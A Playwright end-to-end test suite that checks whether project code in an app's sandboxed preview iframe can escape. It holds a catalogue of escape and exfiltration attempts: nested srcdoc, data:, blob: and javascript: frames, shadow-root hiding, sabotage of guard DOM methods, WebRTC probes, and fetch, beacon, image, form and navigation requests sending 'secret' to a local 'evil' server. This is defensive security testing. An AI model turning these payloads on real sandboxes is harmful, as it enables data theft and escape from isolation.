#!/usr/bin/env node
/**
 * Preview sandbox suite: can project code reach the network, a fresh page realm or another site?
 *
 *   node tests/e2e/preview/sandbox.mjs
 *
 * Real Chromium, the real public/preview.html, and a host page with the app's real CSP (index.html).
 * Every case runs one escape attempt as project code. CSP does not cover WebRTC, and srcdoc and
 * javascript: frames are not subject to frame-src, so those rely on the guard in preview.html.
 */
import { readFileSync } from 'node:fs';
import http from 'node:http';
import { createRequire } from 'node:module';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../../..');
const { chromium } = createRequire('/opt/node-tools/node_modules/')('playwright');
const previewHtml = readFileSync(path.join(root, 'public/preview.html'), 'utf8');
const appCsp = readFileSync(path.join(root, 'index.html'), 'utf8').match(/Content-Security-Policy" content="([^"]+)"/)[1];

const hits = [];
const attacker = http.createServer((req, res) => {
  hits.push(req.url);
  res.setHeader('content-type', 'text/html');
  res.end('<script>top.postMessage({ leak: "another site is on screen" }, "*")</script>');
});
const app = http.createServer((req, res) => {
  res.setHeader('content-type', 'text/html');
  res.end(req.url.startsWith('/preview.html') ? previewHtml : `<!doctype html><meta http-equiv="Content-Security-Policy" content="${appCsp}"><body></body>`);
});
await Promise.all([attacker, app].map((s) => new Promise((r) => s.listen(0, '127.0.0.1', r))));
const evil = `http://127.0.0.1:${attacker.address().port}`;
const origin = `http://127.0.0.1:${app.address().port}`;

/** Markup of a frame whose script reports when it finds WebRTC in its own, fresh realm. */
const PROBE = 'if (typeof RTCPeerConnection === "function") top.postMessage({ leak: "WebRTC in a nested frame" }, "*")';
const attr = (s) => s.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;');
const FRAME = `<iframe srcdoc="${attr(`<script>${PROBE}</script>`)}"></iframe>`;
const js = (s) => JSON.stringify(s).replace(/<\//g, '<\\/');
const HIDDEN = `<p><template shadowrootmode="closed">${FRAME}</template></p>`;

/** name → project code. `leak(text)` reports a way out; `navigates` marks attempts that leave the preview. */
const CASES = {
  'WebRTC in the piece': { code: `if (typeof RTCPeerConnection !== 'undefined' || typeof webkitRTCPeerConnection !== 'undefined') leak('RTCPeerConnection')` },
  'WebRTC in a worker': { code: `new Worker(URL.createObjectURL(new Blob(['postMessage(typeof RTCPeerConnection)']))).onmessage = (e) => { if (e.data !== 'undefined') leak('worker'); }` },
  'WebRTC of an empty nested frame': { code: `const f = document.body.appendChild(document.createElement('iframe')); if (f.contentWindow.RTCPeerConnection) leak('about:blank realm')` },
  'srcdoc frame': { code: `document.body.insertAdjacentHTML('beforeend', ${js(FRAME)})` },
  'srcdoc frame in a shadow root': { code: `const d = document.body.appendChild(document.createElement('div')); d.attachShadow({ mode: 'closed' }).innerHTML = ${js(FRAME)}` },
  'srcdoc frame in a nested shadow root, later': {
    code: `const d = document.body.appendChild(document.createElement('div')); const p = d.attachShadow({ mode: 'closed' }).appendChild(document.createElement('p')); const s = p.attachShadow({ mode: 'open' }); setTimeout(() => { s.innerHTML = ${js(FRAME)}; }, 20)`,
  },
  'srcdoc frame in declarative shadow markup': { html: HIDDEN },
  'srcdoc frame via setHTMLUnsafe': { code: `const d = document.body.appendChild(document.createElement('div')); d.setHTMLUnsafe(${js(HIDDEN)})` },
  'srcdoc frame via document.write while parsing': { html: `<script>document.write(${js(HIDDEN)})</script>` },
  'srcdoc frame via Document.prototype.write': { html: `<script>Document.prototype.write.call(document, ${js(HIDDEN)})</script>` },
  'srcdoc frame in a replaced <html>': { code: `const h = document.createElement('html'); h.innerHTML = ${js(`<body>${FRAME}</body>`)}; document.documentElement.replaceWith(h)` },
  'srcdoc frame after disabling the DOM methods a guard needs': {
    code: `Element.prototype.remove = () => {}; Document.prototype.querySelectorAll = () => []; Object.defineProperty(NodeList.prototype, 'length', { get: () => 0 }); MutationObserver.prototype.observe = () => {}; document.body.insertAdjacentHTML('beforeend', ${js(FRAME)})`,
  },
  'javascript: frame': { code: `const f = document.createElement('iframe'); f.src = 'javascript:' + ${js(PROBE)}; document.body.appendChild(f)` },
  'data: frame': { code: `const f = document.createElement('iframe'); f.src = 'data:text/html,' + encodeURIComponent(${js(`<script>${PROBE}</script>`)}); document.body.appendChild(f)` },
  'blob: frame': { code: `const f = document.createElement('iframe'); f.src = URL.createObjectURL(new Blob([${js(`<script>${PROBE}</script>`)}], { type: 'text/html' })); document.body.appendChild(f)` },
  'object element': { code: `const f = document.createElement('object'); f.type = 'text/html'; f.data = 'data:text/html,' + encodeURIComponent(${js(`<script>${PROBE}</script>`)}); document.body.appendChild(f)` },
  'fetch to another site': { code: `fetch('${evil}/fetch').then(() => leak('fetch'), () => {})` },
  'image from another site': { code: `new Image().src = '${evil}/image?d=secret'` },
  'beacon to another site': { code: `navigator.sendBeacon('${evil}/beacon', 'secret')` },
  'pop-up': { code: `if (window.open('${evil}/popup')) leak('pop-up')` },
  'following a link': { html: `<a id="a" href="${evil}/link">x</a><script>setTimeout(() => document.getElementById('a').click(), 20)</script>` },
  'location to another site': { code: `location.href = '${evil}/location?d=secret'`, navigates: true },
  'meta refresh to another site': { code: `document.head.insertAdjacentHTML('beforeend', '<meta http-equiv="refresh" content="0;url=${evil}/refresh">')`, navigates: true },
  'form post to another site': { code: `const f = document.body.appendChild(document.createElement('form')); f.method = 'post'; f.action = '${evil}/form'; f.submit()` },
  'location to a data: page': { code: `location.href = 'data:text/html,' + encodeURIComponent(${js(`<script>${PROBE}</script>`)})`, navigates: true },
  'location to a blob: page': { code: `location.href = URL.createObjectURL(new Blob([${js(`<script>${PROBE}</script>`)}], { type: 'text/html' }))`, navigates: true },
};

const pageFor = ({ code, html }) =>
  `<!doctype html><html><head></head><body><script>const leak = (what) => parent.postMessage({ leak: what }, '*');</script>${html ?? ''}` +
  `<script>setTimeout(() => { ${code ?? ''} }, 60)</script></body></html>`;

/** Load one piece like the app does; returns the leaks it reported and how often its frame loaded. */
async function attempt(page, html) {
  return page.evaluate(async (doc) => {
    const leaks = [];
    let loads = 0;
    let sent = false;
    const frame = document.createElement('iframe');
    const onMessage = (e) => {
      if (e.data?.leak) leaks.push(e.data.leak);
      if (e.data?.type !== 'cv:boot-ready' || sent || e.source !== frame.contentWindow) return;
      sent = true;
      e.source.postMessage({ type: 'host:load', html: doc, boot: { channel: 'c' } }, '*');
    };
    addEventListener('message', onMessage);
    frame.setAttribute('sandbox', 'allow-scripts allow-pointer-lock');
    frame.onload = () => loads++;
    frame.src = 'preview.html';
    document.body.appendChild(frame);
    await new Promise((r) => setTimeout(r, 800));
    removeEventListener('message', onMessage);
    return { sent, leaks, loads };
  }, html);
}

const browser = await chromium.launch();
let failed = 0;
const report = (name, problems) => {
  if (problems.length) failed++;
  console.log(`${problems.length ? 'FAIL' : 'PASS'}  ${name}${problems.length ? ` — ${problems.join('; ')}` : ''}`);
};
try {
  // Each case has its own page, so messages cannot mix; the pages run side by side.
  const queue = Object.entries(CASES);
  const results = new Map();
  await Promise.all(
    Array.from({ length: 6 }, async () => {
      const page = await browser.newPage();
      await page.goto(origin);
      for (let next = queue.shift(); next; next = queue.shift()) results.set(next[0], await attempt(page, pageFor(next[1])));
      await page.close();
    }),
  );
  for (const [name, spec] of Object.entries(CASES)) {
    const r = results.get(name);
    const problems = r.leaks.map((l) => `leaked: ${l}`);
    if (!r.sent) problems.push('the preview page did not start');
    // The app tells "left the preview" by the third load event (src/preview/frame.ts).
    if (spec.navigates && r.loads !== 3) problems.push(`expected 3 load events, saw ${r.loads}`);
    if (!spec.navigates && r.loads !== 2) problems.push(`expected 2 load events, saw ${r.loads}`);
    report(name, problems);
  }
  report('nothing reached the other site', hits.map((h) => `requested ${h}`));

  // The probes must be able to fail: the same page without the guard leaks.
  const open = await browser.newPage();
  await open.route('**/preview.html', (route) => route.fulfill({ contentType: 'text/html', body: previewHtml.replace(/^\s*lockDown\(\);$/m, '') }));
  await open.goto(origin);
  const [unguarded, nested] = await Promise.all([
    attempt(open, pageFor(CASES['WebRTC in the piece'])),
    browser.newPage().then(async (p) => {
      await p.route('**/preview.html', (route) => route.fulfill({ contentType: 'text/html', body: previewHtml.replace(/^\s*removeNestedFrames\(\);$/m, '') }));
      await p.goto(origin);
      return attempt(p, pageFor(CASES['srcdoc frame']));
    }),
  ]);
  report('the probes detect an unguarded page', [...(unguarded.leaks.length ? [] : ['WebRTC not detected']), ...(nested.leaks.length ? [] : ['nested frame not detected'])]);
} finally {
  await browser.close();
  attacker.close();
  app.close();
}
console.log(failed ? `\n${failed} sandbox check(s) failed` : `\nAll ${Object.keys(CASES).length + 2} sandbox checks passed`);
process.exit(failed ? 1 : 0);
